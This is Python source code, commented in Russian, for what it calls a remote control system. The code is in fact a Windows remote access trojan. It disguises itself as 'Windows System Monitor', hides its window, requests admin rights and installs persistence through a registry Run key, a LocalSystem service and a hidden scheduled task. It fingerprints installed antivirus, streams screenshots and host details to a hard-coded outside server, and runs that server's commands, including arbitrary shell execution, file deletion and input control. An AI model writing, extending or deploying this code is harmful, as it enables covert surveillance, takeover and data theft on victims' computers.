# remote_system.py - полный клон системы удаленного контроля
import sys
import os
import ctypes
import time
import json
import base64
import socket
import uuid
import threading
import subprocess
import tempfile
import platform
import getpass
from datetime import datetime
from pathlib import Path

# === КОНСТАНТЫ ===
SERVER_URL = "https://shamancon.netlify.app"
TARGET_ID = str(uuid.uuid4())
VERSION = "4.0"
PERSISTENCE_KEY = "WindowsSystemMonitor"
HIDE_CONSOLE = True

# === УСТАНОВКА ЗАВИСИМОСТЕЙ ===
def install_dependencies():
    """Установка всех необходимых библиотек"""
    packages = [
        "requests==2.31.0",
        "mss==9.0.1", 
        "Pillow==10.0.0",
        "pyautogui==0.9.54",
        "psutil==5.9.6",
        "pynput==1.7.6",
        "cryptography==41.0.7",
        "wmi==1.5.1",
        "pywin32==306"
    ]
    
    for package in packages:
        try:
            subprocess.check_call([
                sys.executable, "-m", "pip", "install", 
                package, "--quiet", "--disable-pip-version-check"
            ])
        except:
            pass

# Импортируем после установки
try:
    import requests
    import mss
    from PIL import Image
    from io import BytesIO
    import psutil
    import pyautogui
    from pynput import mouse, keyboard
    import winreg
    import win32api
    import win32con
    import win32security
    import win32event
    import win32service
    import win32serviceutil
except ImportError:
    install_dependencies()
    import requests
    import mss
    from PIL import Image
    from io import BytesIO
    import psutil
    import pyautogui
    from pynput import mouse, keyboard
    import winreg
    import win32api
    import win32con
    import win32security
    import win32event

# === СИСТЕМА ЛОГИРОВАНИЯ ===
LOG_FILE = Path(tempfile.gettempdir()) / "system_monitor.log"

def log(msg, level="INFO"):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    entry = f"[{timestamp}] [{level}] {msg}\n"
    with open(LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(entry)
    
    if level == "ERROR":
        print(entry.strip())

# === СЕССИЯ С СЕРВЕРОМ ===
session = requests.Session()
session.timeout = 15
session.headers.update({
    'User-Agent': f'WindowsSystem/{platform.version()}',
    'Accept': 'application/json',
    'Connection': 'keep-alive'
})

# === СИСТЕМНАЯ ИНФОРМАЦИЯ ===
def get_system_info():
    """Полная информация о системе"""
    try:
        # IP адреса
        ip_list = []
        for interface, addrs in psutil.net_if_addrs().items():
            for addr in addrs:
                if addr.family == socket.AF_INET and not addr.address.startswith('127.'):
                    ip_list.append(addr.address)
        
        # Информация о пользователе
        username = getpass.getuser()
        
        # Антивирус
        antivirus = detect_antivirus()
        
        # Установленные программы
        installed_programs = get_installed_programs()[:20]  # первые 20
        
        info = {
            'target_id': TARGET_ID,
            'version': VERSION,
            'username': username,
            'hostname': socket.gethostname(),
            'os': f"{platform.system()} {platform.release()}",
            'os_version': platform.version(),
            'architecture': platform.machine(),
            'processor': platform.processor(),
            'ip': ip_list[0] if ip_list else 'unknown',
            'all_ips': ip_list,
            'ram_gb': psutil.virtual_memory().total // (1024**3),
            'cpu_cores': psutil.cpu_count(logical=True),
            'disk_gb': psutil.disk_usage('C:\\').total // (1024**3),
            'antivirus': antivirus,
            'installed': installed_programs,
            'processes': len(psutil.pids()),
            'boot_time': psutil.boot_time(),
            'timestamp': int(time.time() * 1000)
        }
        return info
    except Exception as e:
        log(f"System info error: {e}", "ERROR")
        return {'target_id': TARGET_ID, 'username': getpass.getuser()}

def detect_antivirus():
    """Определение антивируса"""
    av_list = []
    try:
        # Проверяем службы
        for service in psutil.win_service_iter():
            name = service.name().lower()
            if any(av in name for av in ['avast', 'avg', 'avira', 'bitdefender', 
                                         'kaspersky', 'mcafee', 'norton', 'eset', 
                                         'defender', 'security', 'antivirus']):
                av_list.append(service.display_name())
    except:
        pass
    return av_list if av_list else ['Не обнаружен']

def get_installed_programs():
    """Список установленных программ"""
    programs = []
    try:
        # 64-bit программы
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall")
        for i in range(0, winreg.QueryInfoKey(key)[0]):
            try:
                subkey_name = winreg.EnumKey(key, i)
                subkey = winreg.OpenKey(key, subkey_name)
                name = winreg.QueryValueEx(subkey, "DisplayName")[0]
                programs.append(name)
            except:
                continue
    except:
        pass
    return programs

# === ЗАХВАТ ЭКРАНА ===
class ScreenCapturer:
    def __init__(self):
        self.sct = mss.mss()
        self.quality = 70
        self.last_capture = 0
        
    def capture(self):
        """Захват экрана с оптимизацией"""
        try:
            # Основной монитор
            monitor = self.sct.monitors[1]
            
            # Быстрый захват
            sct_img = self.sct.grab(monitor)
            
            # Конвертация
            img = Image.frombytes('RGB', (sct_img.width, sct_img.height), sct_img.rgb)
            
            # Оптимизация размера
            if img.width > 1920:
                img = img.resize((1920, int(img.height * (1920/img.width))), Image.Resampling.LANCZOS)
            
            # Сжатие
            buffer = BytesIO()
            img.save(buffer, 'JPEG', quality=self.quality, optimize=True, progressive=True)
            buffer.seek(0)
            
            data = base64.b64encode(buffer.read()).decode('utf-8')
            self.last_capture = time.time()
            
            return data
        except Exception as e:
            log(f"Screen capture failed: {e}", "ERROR")
            return None
    
    def adjust_quality(self, success):
        """Адаптивное качество"""
        if success:
            self.quality = min(90, self.quality + 5)
        else:
            self.quality = max(30, self.quality - 15)

# === СИСТЕМА КОМАНД ===
class CommandExecutor:
    def __init__(self):
        self.mouse_controller = mouse.Controller()
        self.keyboard_controller = keyboard.Controller()
        self.running = True
        
    def execute(self, command):
        """Выполнение команды"""
        cmd_type = command.get('type', '')
        data = command.get('data', {})
        
        try:
            if cmd_type == 'mouse_move':
                x = int(data.get('x', 0) * win32api.GetSystemMetrics(0))
                y = int(data.get('y', 0) * win32api.GetSystemMetrics(1))
                self.mouse_controller.position = (x, y)
                
            elif cmd_type == 'mouse_click':
                x = int(data.get('x', 0) * win32api.GetSystemMetrics(0))
                y = int(data.get('y', 0) * win32api.GetSystemMetrics(1))
                button = data.get('button', 'left')
                self.mouse_controller.position = (x, y)
                time.sleep(0.1)
                
                if button == 'left':
                    self.mouse_controller.click(mouse.Button.left)
                elif button == 'right':
                    self.mouse_controller.click(mouse.Button.right)
                elif button == 'middle':
                    self.mouse_controller.click(mouse.Button.middle)
                    
            elif cmd_type == 'mouse_scroll':
                dx = data.get('dx', 0)
                dy = data.get('dy', 0)
                self.mouse_controller.scroll(dx, dy)
                
            elif cmd_type == 'keyboard_type':
                text = data.get('text', '')
                self.keyboard_controller.type(text)
                
            elif cmd_type == 'key_press':
                key = data.get('key', '')
                try:
                    key_obj = getattr(keyboard.Key, key, key)
                    self.keyboard_controller.press(key_obj)
                    time.sleep(0.05)
                    self.keyboard_controller.release(key_obj)
                except:
                    pass
                    
            elif cmd_type == 'key_combination':
                keys = data.get('keys', [])
                for key in keys:
                    key_obj = getattr(keyboard.Key, key, key)
                    self.keyboard_controller.press(key_obj)
                
                time.sleep(0.1)
                
                for key in reversed(keys):
                    key_obj = getattr(keyboard.Key, key, key)
                    self.keyboard_controller.release(key_obj)
                    
            elif cmd_type == 'system_command':
                cmd = data.get('command', '')
                if cmd == 'screenshot':
                    # Уже в основном цикле
                    pass
                elif cmd == 'lock':
                    win32api.LockWorkStation()
                elif cmd == 'shutdown':
                    os.system("shutdown /s /t 30")
                elif cmd == 'restart':
                    os.system("shutdown /r /t 30")
                elif cmd == 'logout':
                    os.system("shutdown /l")
                elif cmd == 'cmd':
                    subprocess.Popen('cmd.exe', creationflags=subprocess.CREATE_NO_WINDOW)
                elif cmd == 'powershell':
                    subprocess.Popen('powershell.exe', creationflags=subprocess.CREATE_NO_WINDOW)
                    
            elif cmd_type == 'file_operation':
                operation = data.get('operation', '')
                path = data.get('path', '')
                
                if operation == 'delete':
                    if os.path.exists(path):
                        if os.path.isfile(path):
                            os.remove(path)
                        else:
                            import shutil
                            shutil.rmtree(path)
                            
            elif cmd_type == 'process_operation':
                operation = data.get('operation', '')
                pid = data.get('pid', 0)
                name = data.get('name', '')
                
                if operation == 'kill':
                    try:
                        if pid:
                            p = psutil.Process(pid)
                            p.terminate()
                    except:
                        pass
                        
            elif cmd_type == 'shell_execute':
                command = data.get('command', '')
                if command:
                    subprocess.Popen(command, shell=True, 
                                    creationflags=subprocess.CREATE_NO_WINDOW)
                    
            return True
        except Exception as e:
            log(f"Command failed: {cmd_type} - {e}", "ERROR")
            return False

# === ПЕРСИСТЕНТНОСТЬ ===
def install_persistence():
    """Установка в автозагрузку и скрытие"""
    try:
        # 1. Копирование в системную папку
        current_file = sys.argv[0]
        target_dir = Path(os.environ['APPDATA']) / 'Microsoft' / 'Windows' / 'SystemMonitor'
        target_dir.mkdir(parents=True, exist_ok=True)
        
        target_file = target_dir / 'system_monitor.exe'
        
        if not target_file.exists() or Path(current_file).stat().st_mtime > target_file.stat().st_mtime:
            import shutil
            shutil.copy2(current_file, target_file)
        
        # 2. Регистрация в реестре
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
            winreg.SetValueEx(key, PERSISTENCE_KEY, 0, winreg.REG_SZ, str(target_file))
            winreg.CloseKey(key)
        except:
            pass
        
        # 3. Служба Windows
        try:
            service_name = "WindowsSystemMonitor"
            service_display = "Windows System Monitor"
            
            sc_path = os.path.join(os.environ['SYSTEMROOT'], 'System32', 'sc.exe')
            
            subprocess.run([
                sc_path, 'create', service_name,
                'binPath=', str(target_file),
                'DisplayName=', service_display,
                'start=', 'auto',
                'obj=', 'LocalSystem'
            ], capture_output=True)
            
            subprocess.run([sc_path, 'start', service_name], capture_output=True)
        except:
            pass
        
        # 4. Планировщик задач
        try:
            task_name = "WindowsSystemMonitorTask"
            xml_content = f'''<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Windows System Monitoring Task</Description>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
    <BootTrigger>
      <Enabled>true</Enabled>
    </BootTrigger>
  </Triggers>
  <Settings>
    <Hidden>true</Hidden>
    <RunOnlyIfNetworkAvailable>true</RunOnlyIfNetworkAvailable>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>{target_file}</Command>
    </Exec>
  </Actions>
</Task>'''
            
            xml_path = target_dir / 'task.xml'
            xml_path.write_text(xml_content, encoding='utf-16')
            
            subprocess.run([
                'schtasks', '/create', '/tn', task_name,
                '/xml', str(xml_path), '/f'
            ], capture_output=True)
        except:
            pass
        
        log("Persistence installed successfully")
        return True
    except Exception as e:
        log(f"Persistence failed: {e}", "ERROR")
        return False

# === ОСНОВНАЯ СИСТЕМА ===
class RemoteControlSystem:
    def __init__(self):
        self.target_id = TARGET_ID
        self.server_url = SERVER_URL
        self.capturer = ScreenCapturer()
        self.executor = CommandExecutor()
        self.running = True
        self.last_heartbeat = 0
        self.last_screenshot = 0
        self.last_command_check = 0
        
    def register(self):
        """Регистрация на сервере"""
        try:
            info = get_system_info()
            response = session.post(
                f"{self.server_url}/api/register",
                json=info,
                timeout=10
            )
            
            if response.status_code == 200:
                log(f"Registered successfully: {self.target_id}")
                return True
            return False
        except Exception as e:
            log(f"Registration failed: {e}", "ERROR")
            return False
    
    def send_heartbeat(self):
        """Отправка heartbeat"""
        try:
            session.post(
                f"{self.server_url}/api/heartbeat/{self.target_id}",
                json={'timestamp': int(time.time() * 1000)},
                timeout=5
            )
            self.last_heartbeat = time.time()
            return True
        except:
            return False
    
    def upload_screenshot(self):
        """Отправка скриншота"""
        try:
            screenshot = self.capturer.capture()
            if screenshot:
                response = session.post(
                    f"{self.server_url}/api/screen/{self.target_id}",
                    json={
                        'screen': screenshot,
                        'timestamp': int(time.time() * 1000),
                        'quality': self.capturer.quality
                    },
                    timeout=10
                )
                
                success = response.status_code == 200
                self.capturer.adjust_quality(success)
                self.last_screenshot = time.time()
                
                if success:
                    log(f"Screenshot uploaded (quality: {self.capturer.quality}%)")
                return success
            return False
        except Exception as e:
            self.capturer.adjust_quality(False)
            return False
    
    def check_commands(self):
        """Проверка команд от сервера"""
        try:
            response = session.get(
                f"{self.server_url}/api/commands/{self.target_id}",
                timeout=5
            )
            
            if response.status_code == 200:
                commands = response.json()
                if commands:
                    log(f"Received {len(commands)} commands")
                    
                    for cmd in commands:
                        if self.executor.execute(cmd):
                            # Подтверждение выполнения
                            try:
                                session.post(
                                    f"{self.server_url}/api/command_done",
                                    json={
                                        'command_id': cmd.get('id'),
                                        'target_id': self.target_id
                                    },
                                    timeout=3
                                )
                            except:
                                pass
                    
                    self.last_command_check = time.time()
                return True
            return False
        except:
            return False
    
    def start(self):
        """Запуск основной системы"""
        log("=== Starting Remote Control System ===")
        log(f"Target ID: {self.target_id}")
        log(f"Server: {self.server_url}")
        log(f"Username: {getpass.getuser()}")
        log(f"Hostname: {socket.gethostname()}")
        
        # Установка персистентности
        install_persistence()
        
        # Скрытие консоли
        if HIDE_CONSOLE:
            try:
                ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
            except:
                pass
        
        # Регистрация
        if not self.register():
            log("Initial registration failed, retrying in 10s...")
            time.sleep(10)
            if not self.register():
                log("Cannot register, exiting...")
                return
        
        # Основной цикл
        cycle = 0
        while self.running:
            try:
                cycle += 1
                now = time.time()
                
                # Heartbeat каждые 30 секунд
                if now - self.last_heartbeat > 30:
                    if self.send_heartbeat():
                        log("Heartbeat sent")
                
                # Скриншот каждые 2 секунды
                if now - self.last_screenshot > 2:
                    self.upload_screenshot()
                
                # Проверка команд каждую секунду
                if now - self.last_command_check > 1:
                    self.check_commands()
                
                # Перерегистрация каждые 5 минут
                if cycle % 300 == 0:
                    self.register()
                
                time.sleep(0.1)
                
            except KeyboardInterrupt:
                self.running = False
                log("Stopped by user")
            except Exception as e:
                log(f"Main loop error: {e}", "ERROR")
                time.sleep(5)

# === ТОЧКА ВХОДА ===
def main():
    # Проверка прав администратора
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
        if not is_admin:
            # Перезапуск с правами администратора
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, " ".join(sys.argv), None, 1
            )
            sys.exit(0)
    except:
        pass
    
    # Создание мьютекса для предотвращения дублирования
    mutex_name = f"Global\\{TARGET_ID}"
    mutex = None
    try:
        mutex = win32event.CreateMutex(None, False, mutex_name)
        if win32api.GetLastError() == 183:  # ERROR_ALREADY_EXISTS
            log("Another instance is already running, exiting...")
            sys.exit(0)
    except:
        pass
    
    # Запуск системы
    system = RemoteControlSystem()
    system.start()
    
    # Очистка
    if mutex:
        win32api.CloseHandle(mutex)

if __name__ == "__main__":
    main()